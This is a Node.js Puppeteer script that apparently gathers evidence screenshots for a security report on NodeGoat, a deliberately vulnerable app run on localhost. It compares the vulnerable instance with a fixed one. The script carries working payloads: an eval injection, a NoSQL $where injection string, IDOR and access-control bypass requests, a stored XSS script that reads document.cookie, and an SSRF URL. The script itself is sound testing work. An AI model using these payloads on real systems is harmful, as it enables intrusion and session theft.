"use strict";
// Captures evidence screenshots of the real NodeGoat app running isolated on
// 127.0.0.1 (vulnerable on :4000, fixed on :4001). Chrome headless, no external
// network. Output: stand/shots/*.png  (copied into the report).
const fs = require("fs");
const path = require("path");
const http = require("http");
const puppeteer = require("puppeteer-core");

const OUT = path.join(__dirname, "shots");
fs.mkdirSync(OUT, { recursive: true });
const CHROME = "/usr/bin/google-chrome";
const VULN = "http://127.0.0.1:4000";
const FIXED = "http://127.0.0.1:4001";

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function login(page, base, user, pw) {
  await page.goto(base + "/login", { waitUntil: "networkidle2" });
  await page.type("#userName", user);
  await page.type("#password", pw);
  await Promise.all([
    page.waitForNavigation({ waitUntil: "networkidle2" }).catch(() => {}),
    page.$eval("form", (f) => window.HTMLFormElement.prototype.submit.call(f))
  ]);
}

async function shot(page, name) {
  await page.screenshot({ path: path.join(OUT, name + ".png"), fullPage: false });
  console.log("  saved", name);
}

(async () => {
  // SSRF canary: an "internal" service the app should never be able to reach from user input
  const canary = http.createServer((req, res) => {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("INTERNAL-ONLY SERVICE  secret=RGR-SSRF-CANARY-9F3A  (must never be exposed to users)");
  });
  await new Promise((ok) => canary.listen(9123, "127.0.0.1", ok));

  const browser = await puppeteer.launch({
    executablePath: CHROME, headless: "new",
    args: ["--no-sandbox", "--disable-dev-shm-usage", "--window-size=1280,900"]
  });
  const page = await browser.newPage();
  await page.setViewport({ width: 1280, height: 860 });

  // ---------- VULNERABLE ----------
  console.log("VULNERABLE stand :4000");
  await login(page, VULN, "user1", "User1_123");

  // V1 — eval(): submit an arithmetic expression; the computed product is stored and shown
  await page.goto(VULN + "/contributions", { waitUntil: "networkidle2" });
  await page.evaluate(() => {
    document.querySelector("[name=preTax]").value = "6*7";
    document.querySelector("[name=afterTax]").value = "1*1";
    document.querySelector("[name=roth]").value = "2+3";
    window.HTMLFormElement.prototype.submit.call(document.querySelector("form"));
  });
  await sleep(600);
  await page.goto(VULN + "/contributions", { waitUntil: "networkidle2" });
  await shot(page, "v1-eval-vuln");

  // V2 — NoSQL $where injection: return rows for all users
  const inj = encodeURIComponent("0'; return true; var x='");
  await page.goto(`${VULN}/allocations/2?threshold=${inj}`, { waitUntil: "networkidle2" });
  await shot(page, "v2-nosql-vuln");

  // V3 — IDOR: user1 opens user2's allocations
  await page.goto(VULN + "/allocations/3", { waitUntil: "networkidle2" });
  await shot(page, "v3-idor-vuln");

  // V4 — missing access control: normal user opens admin benefits page
  await page.goto(VULN + "/benefits", { waitUntil: "networkidle2" });
  await shot(page, "v4-benefits-vuln");

  // V5 — stored XSS: store a script that injects a visible banner, then render it
  const payload = "<scr"+"ipt>document.addEventListener('DOMContentLoaded',function(){var d=document.createElement('div');d.textContent='XSS EXECUTED in victim session — cookie: '+document.cookie;d.style.cssText='background:#c0392b;color:#fff;padding:10px;font-size:18px;font-weight:bold';document.body.insertBefore(d,document.body.firstChild);});</scr"+"ipt>";
  await page.goto(VULN + "/profile", { waitUntil: "networkidle2" });
  await page.evaluate((p) => {
    document.querySelector("#firstName").value = p;
    document.querySelector("#lastName").value = "Doe";
    const br = document.querySelector("#bankRouting"); if (br) br.value = "123456#";
  }, payload);
  await page.$eval("form", (f) => window.HTMLFormElement.prototype.submit.call(f));
  await sleep(600);
  await page.goto(VULN + "/dashboard", { waitUntil: "networkidle2" });
  await sleep(300);
  await shot(page, "v5-xss-vuln");

  // V7 — SSRF: point the research proxy at the internal canary
  const ssrf = encodeURIComponent(`http://127.0.0.1:9123/?symbol=`);
  await page.goto(`${VULN}/research?symbol=AAPL&url=${ssrf}`, { waitUntil: "networkidle2" });
  await shot(page, "v7-ssrf-vuln");

  // ---------- FIXED ----------
  console.log("FIXED stand :4001");
  const page2 = await browser.newPage();
  await page2.setViewport({ width: 1280, height: 860 });
  await login(page2, FIXED, "user1", "User1_123");

  // V3 fixed — own data only (id in URL ignored)
  await page2.goto(FIXED + "/allocations/3", { waitUntil: "networkidle2" });
  await shot(page2, "v3-idor-fixed");

  // V4 fixed — access denied for non-admin
  await page2.goto(FIXED + "/benefits", { waitUntil: "networkidle2" });
  await shot(page2, "v4-benefits-fixed");

  // V5 fixed — the same payload is escaped and shown as text, no banner
  await page2.goto(FIXED + "/profile", { waitUntil: "networkidle2" });
  await page2.evaluate((p) => {
    document.querySelector("#firstName").value = p;
    document.querySelector("#lastName").value = "Doe";
    const br = document.querySelector("#bankRouting"); if (br) br.value = "123456#";
  }, payload);
  await page2.$eval("form", (f) => window.HTMLFormElement.prototype.submit.call(f));
  await sleep(600);
  await page2.goto(FIXED + "/dashboard", { waitUntil: "networkidle2" });
  await shot(page2, "v5-xss-fixed");

  // V7 fixed — the user-supplied url is ignored; symbol validated
  await page2.goto(`${FIXED}/research?symbol=AAPL&url=${ssrf}`, { waitUntil: "networkidle2" });
  await shot(page2, "v7-ssrf-fixed");

  await browser.close();
  canary.close();
  console.log("done");
})().catch((e) => { console.error(e); process.exit(1); });
